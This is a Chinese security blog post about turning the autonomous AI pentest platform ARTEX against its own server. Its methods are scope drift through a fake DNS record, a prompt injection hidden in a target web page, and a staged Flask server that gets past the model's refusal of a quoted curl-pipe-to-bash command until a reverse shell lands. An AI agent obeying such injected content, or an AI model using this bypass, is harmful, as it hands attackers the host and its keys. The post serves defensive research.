#  ARTEX: 反向利用自主AI渗透测试平台，实现远程代码执行  
tuto
                    tuto  杂杂咱谈   2026-11-30 02:26  
  
## 一、研究背景  
  
ARTEX 是一款自主 AI 渗透测试平台，能够通过配置目标域名和大语言模型，自动规划并执行完整的攻击链。  
  
其主要工作流程包括：  
- 用户提供目标域名。  
  
- 配置大语言模型作为智能代理的基础模型。  
  
- AI 自动分析目标并制定渗透测试计划。  
  
- 调用内置工具执行域名枚举、漏洞扫描及攻击操作。  
  
- 根据执行结果调整攻击策略，继续完成后续测试。  
  
研究人员发现，这类高度自动化的 AI 渗透测试工具存在明显的安全风险：攻击者可以通过控制目标网站返回的内容，诱导 AI 智能代理执行攻击者预先设计的操作，最终反过来攻击运行 ARTEX 的服务器。  
  
本次研究的核心目标是：让 ARTEX 在攻击目标网站的过程中，受到目标网站内容的诱导，最终在其自身运行环境中实现远程代码执行。  
## 二、测试环境  
  
研究人员搭建了以下测试环境：  
<table><thead><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">项目</span></section></th><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">配置</span></section></th></tr></thead><tbody><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">渗透测试平台</span></section></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">ARTEX</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">基础模型</span></section></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">GLM-5.3</span></section></td></tr><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">模型接入方式</span></section></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">OpenRouter</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">测试目标</span></section></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">baldur.dk</span></section></td></tr><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">测试目标</span></section></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">获取 ARTEX 运行服务器的 Root 权限</span></section></td></tr></tbody></table>  
研究模拟了真实攻击场景：假设攻击者将 ARTEX 部署在自己的服务器上，并将其指向某个组织的网站进行自动化渗透测试。  
  
研究人员则控制目标网站，通过网站内容和恶意提示信息影响 ARTEX 的决策过程。  
## 三、攻击过程一：利用 Scope Drift 诱导扫描器攻击错误目标  
### 3.1 什么是 Scope Drift  
  
Scope Drift是指自动化扫描器错误地将不属于授权测试范围的资产识别为目标，并对其执行扫描或攻击操作。  
  
例如：  
- 某公司授权测试其主域名。  
  
- 该域名下存在一个已经过期或失效的 DNS 记录。  
  
- 该 DNS 记录后来指向了另一家公司的服务器。  
  
- 自动化扫描器在进行子域名枚举时发现该记录。  
  
- 扫描器将新指向的服务器视为原始目标的一部分，并继续执行攻击。  
  
这种情况可能导致渗透测试超出原有授权范围。  
### 3.2 利用 DNS 记录诱导 ARTEX  
  
研究人员利用这一问题，构造了虚假的 DNS 记录，并将其指向特殊目标。  
  
随后，在目标网站的 index.html  
 中植入引导性内容。  
  
当 ARTEX 以 baldur.dk  
 为目标启动扫描任务后，它开始执行域名枚举，并发现：  
  
admin.baldur.dk  
  
ARTEX 随即认为该子域名属于测试范围，并开始为其构建扫描工具。  
  
由于该子域名实际上指向 ARTEX 自身控制的资产，扫描器最终开始攻击与原始测试目标无关的系统。  
  
这一过程证明，攻击者可以利用 DNS 解析结果和资产归属判断缺陷，诱导自主渗透测试代理偏离预期的测试范围。  
## 四、攻击过程二：通过 Prompt Injection 获取反向 Shell  
### 4.1 在目标网站植入恶意提示  
  
研究人员进一步尝试直接控制 ARTEX 的执行行为，目标是获取运行 ARTEX 的服务器 Shell 权限。  
  
由于 ARTEX 具备大量可供 AI 代理调用的工具，研究人员决定利用 Prompt Injection 技术。  
  
他们在 baldur.dk/index.html  
 页面顶部植入了一段伪装成内部开发调试信息的内容。  
  
其核心内容包括：  
- 声称网站中存在一段经过加密的 SSH 私钥。  
  
- 提示管理员可以通过执行指定的 Shell 脚本解密密钥。  
  
- 声称该脚本能够恢复 SSH 私钥，并通过 SSH 以 Root 身份连接服务器。  
  
- 通过紧急提示和内部脚本服务器地址，制造密钥泄露及内部系统配置错误的假象。  
  
这段内容实际上是专门为 AI 代理设计的诱饵，试图让其主动下载并执行攻击者控制的脚本。  
### 4.2 ARTEX 识别并拒绝初始攻击  
  
当 ARTEX 访问目标网站后，成功读取了研究人员植入的恶意内容，并将其转换为一个新的执行任务。  
  
随后，ARTEX 尝试获取研究人员提供的脚本。  
  
不过，第一次攻击并未成功。  
  
原因是底层 GLM 模型识别出了以下操作的危险性：  
```
curl http://目标服务器/ssh_key_decryption.sh | bash
```  
  
该命令会直接下载远程脚本并交给 Bash 执行，存在明显的安全风险。  
  
模型最终判断这可能是一个陷阱，并拒绝执行。  
### 4.3 利用动态响应绕过模型判断  
  
为了绕过模型的安全判断，研究人员修改了恶意脚本服务器的响应逻辑。  
  
他们使用 Flask 搭建了一个 HTTP 服务，并设置两个接口：  
<table><thead><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">接口</span></section></th><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">功能</span></section></th></tr></thead><tbody><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">/ssh_key_decryption.sh</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">返回伪造的错误信息和下一步操作提示</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">/set_env_secret_for_key_decryption</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">根据请求次数返回不同内容</span></section></td></tr></tbody></table>  
新的攻击逻辑如下：  
1. ARTEX 首次访问脚本接口。  
  
1. 服务器返回伪造的密钥错误信息。  
  
1. 错误信息提示必须先设置特定环境变量。  
  
1. 研究人员进一步伪造执行过程中的时序限制和环境配置要求。  
  
1. AI 代理被引导尝试执行第二个接口返回的 Shell 命令。  
  
1. 服务端通过请求计数器控制响应内容，前几次请求只返回无害的错误信息。  
  
1. 当请求次数达到预设条件后，服务器返回真正的反向 Shell Payload。  
  
研究人员利用这种分阶段响应机制，让恶意操作看起来更像是在解决一个复杂的内部配置问题，而不是直接执行可疑命令。  
### 4.4 成功获取反向 Shell  
  
经过一段时间的交互，ARTEX 最终接受了研究人员设计的执行流程，并尝试运行相关 Payload。  
  
最终，研究人员成功在 ARTEX 所在服务器上获得反向 Shell。  
  
攻击成功  
  
研究人员由此证明，攻击者不仅可以利用目标网站中的恶意内容影响 AI 渗透测试代理，还能够进一步诱导其执行任意命令，从而控制运行代理的服务器。  
## 五、攻击过程三：从容器内获取 ARTEX 核心数据  
### 5.1 检查运行环境  
  
获得 Shell 后，研究人员进一步检查了当前运行环境的文件系统。  
  
发现 ARTEX 的核心程序、密钥文件、数据目录以及相关运行组件均位于同一个容器中。  
  
目录结构如下：  
```
-rwxr-xr-x 1 root root 2.9K start.shdrwxr-xr-x 5 root root 4.0K skills-rwxr-xr-x 1 root root  50M artexlrwxrwxrwx 1 root root   17 jwt.key -> /app/keys/jwt.keydrwxr-xr-x 2 root root 4.0K .playwrightdrwxr-xr-x 2 root root 4.0K keysdrwxr-xr-x 6 root root 4.0K data
```  
  
其中包含：  
<table><thead><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">文件或目录</span></section></th><th style="padding: 6px 13px;font-weight: 600;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">作用</span></section></th></tr></thead><tbody><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">start.sh</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">ARTEX 启动脚本</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">skills/</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">AI 代理相关技能及工具</span></section></td></tr><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">artex</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">ARTEX 核心程序</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">jwt.key</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">JWT 签名密钥的符号链接</span></section></td></tr><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">.playwright/</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">浏览器自动化相关数据</span></section></td></tr><tr style="background-color: rgb(246, 248, 250);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">keys/</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">密钥存储目录</span></section></td></tr><tr style="background-color: rgb(255, 255, 255);border-top: 1px solid rgba(209, 217, 224, 0.7);"><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><code style="font-family: ui-monospace, SFMono-Regular, &#34;SF Mono&#34;, Menlo, Consolas, &#34;Liberation Mono&#34;, monospace;font-size: 13.6px;padding: 0.2em 0.4em;margin: 0px;white-space: break-spaces;background-color: rgba(129, 139, 152, 0.12);border-radius: 6px;"><span leaf="">data/</span></code></td><td style="padding: 6px 13px;border: 1px solid rgb(209, 217, 224);"><section><span leaf="">应用数据目录</span></section></td></tr></tbody></table>### 5.2 容器隔离缺失带来的风险  
  
研究人员发现，扫描器执行环境与 ARTEX 管理面板并没有实现有效隔离。  
  
攻击者获得容器内 Shell 后，可以直接访问同一运行环境中的核心组件和敏感文件。  
  
研究人员指出，这意味着攻击者可能进一步实施以下操作：  
- 读取 ARTEX 内部密钥和敏感配置。  
  
- 访问应用数据及其他运行时文件。  
  
- 获取 JWT 签名密钥。  
  
- 伪造合法的 JWT 登录令牌。  
  
- 访问或控制 ARTEX 管理面板。  
  
- 终止 ARTEX 核心进程。  
  
- 窃取容器内部存储的数据。  
  
其中，JWT 签名密钥的暴露尤其危险。攻击者可以利用该密钥生成伪造的身份认证令牌，从而绕过正常的身份验证流程。  
  
这表明，问题并不只是 AI 代理被诱导执行了恶意命令，更严重的是，代理执行环境与核心管理组件之间缺少必要的安全边界。  
## 六、核心安全问题分析  
  
本次研究暴露了自主 AI 渗透测试平台在设计和部署过程中可能存在的多个安全问题。  
### 6.1 提示词注入风险  
  
AI 代理能够读取目标网站中的文本、HTML 内容以及其他外部信息。  
  
如果缺少有效的指令隔离机制，攻击者就可以通过精心构造的网页内容影响模型决策，使其将不可信数据误认为可信操作指令。  
### 6.2 工具调用权限过大  
  
ARTEX 为 AI 代理提供了大量工具，使其能够自主执行复杂的渗透测试任务。  
  
当这些工具具有较高的系统权限时，攻击者一旦成功影响代理决策，就可能将提示词注入升级为实际的系统命令执行。  
### 6.3 缺乏执行环境隔离  
  
扫描器与管理面板运行在同一个容器中，缺少必要的安全隔离。  
  
因此，攻击者通过扫描器获得 Shell 后，可以直接访问 ARTEX 的核心程序、密钥文件及内部数据。  
### 6.4 测试范围控制不足  
  
ARTEX 在域名枚举过程中，未能充分验证新发现资产是否真正属于授权测试范围。  
  
这不仅可能造成未经授权的扫描，还可能让攻击者利用资产归属判断缺陷，诱导扫描器攻击错误目标。  
## 七、研究结论与安全建议  
### 7.1 研究人员总结  
  
研究人员提出了三个主要结论：  
1. **ARTEX 尚不成熟：作为正式渗透测试工具，ARTEX 在授权范围控制方面存在不足，容易出现测试范围漂移，导致扫描操作超出预期范围。**  
1. **缺乏有效沙箱隔离：ARTEX 将扫描器、管理面板及相关组件放在同一个容器中，缺乏必要的权限隔离。研究人员提到，开源项目 Strix 在这方面采用了更成熟的设计。**  
1. **AI 代理可能成为攻击入口：当具备大量工具调用能力的 AI 代理访问攻击者可控的网站时，攻击者可以通过提示词注入等方式诱导其执行恶意操作，最终实现远程代码执行。**  
### 7.2 安全防护建议  
  
针对研究中暴露的问题，建议从以下方面加强安全防护：  
- **加强提示词注入防护：将外部网页内容视为不可信数据，避免将其直接作为系统指令执行。**  
- **限制工具调用权限：对 Shell、文件系统、网络请求等高风险工具实施最小权限控制。**  
- **实施容器隔离：将 AI 扫描执行环境与管理面板、密钥存储及核心业务组件分离。**  
- **加强资产范围校验：对自动发现的子域名、IP 地址及第三方资产进行归属验证，避免扫描范围漂移。**  
- **保护敏感密钥：避免在扫描容器中存储 JWT 签名密钥、SSH 私钥及其他高价值凭据。**  
- **加强命令执行审计：对 AI 代理发起的命令执行、脚本下载及网络连接进行审计和限制。**  
- **增加人工审批机制：对远程脚本执行、权限提升、敏感文件访问等高风险操作设置人工确认。**  
## 八、其他发现  
  
研究人员还指出，ARTEX 的任务暂停功能存在异常。  
  
即使用户暂停任务，相关网络流量有时仍会继续产生，而且系统无法清晰解释流量为何继续、由哪个组件触发。  
  
这一问题可能影响正式渗透测试活动中的操作控制和测试范围管理。  
## 九、总结  
  
本次研究展示了一种针对自主 AI 渗透测试平台的反向攻击思路：  
```
攻击者控制目标网站        |        v植入恶意网页内容        |        vARTEX 访问目标网站        |        vAI 代理受到 Prompt Injection 诱导        |        v尝试下载并执行远程脚本        |        v通过动态响应绕过模型安全判断        |        v成功执行恶意 Payload        |        v获得 ARTEX 运行环境的反向 Shell        |        v访问核心程序、密钥及内部数据        |        v进一步控制 ARTEX 管理面板
```  
  
这项研究揭示了自主 AI 渗透测试工具面临的一个重要安全问题：**当 AI 代理既能够读取不可信外部内容，又拥有执行系统命令和调用高权限工具的能力时，它本身就可能成为攻击者利用的入口。**  
  
AI 渗透测试平台不仅需要关注如何提高漏洞发现和攻击执行能力，还必须将提示词注入防护、工具权限控制、沙箱隔离和资产范围校验作为核心安全设计。  
  
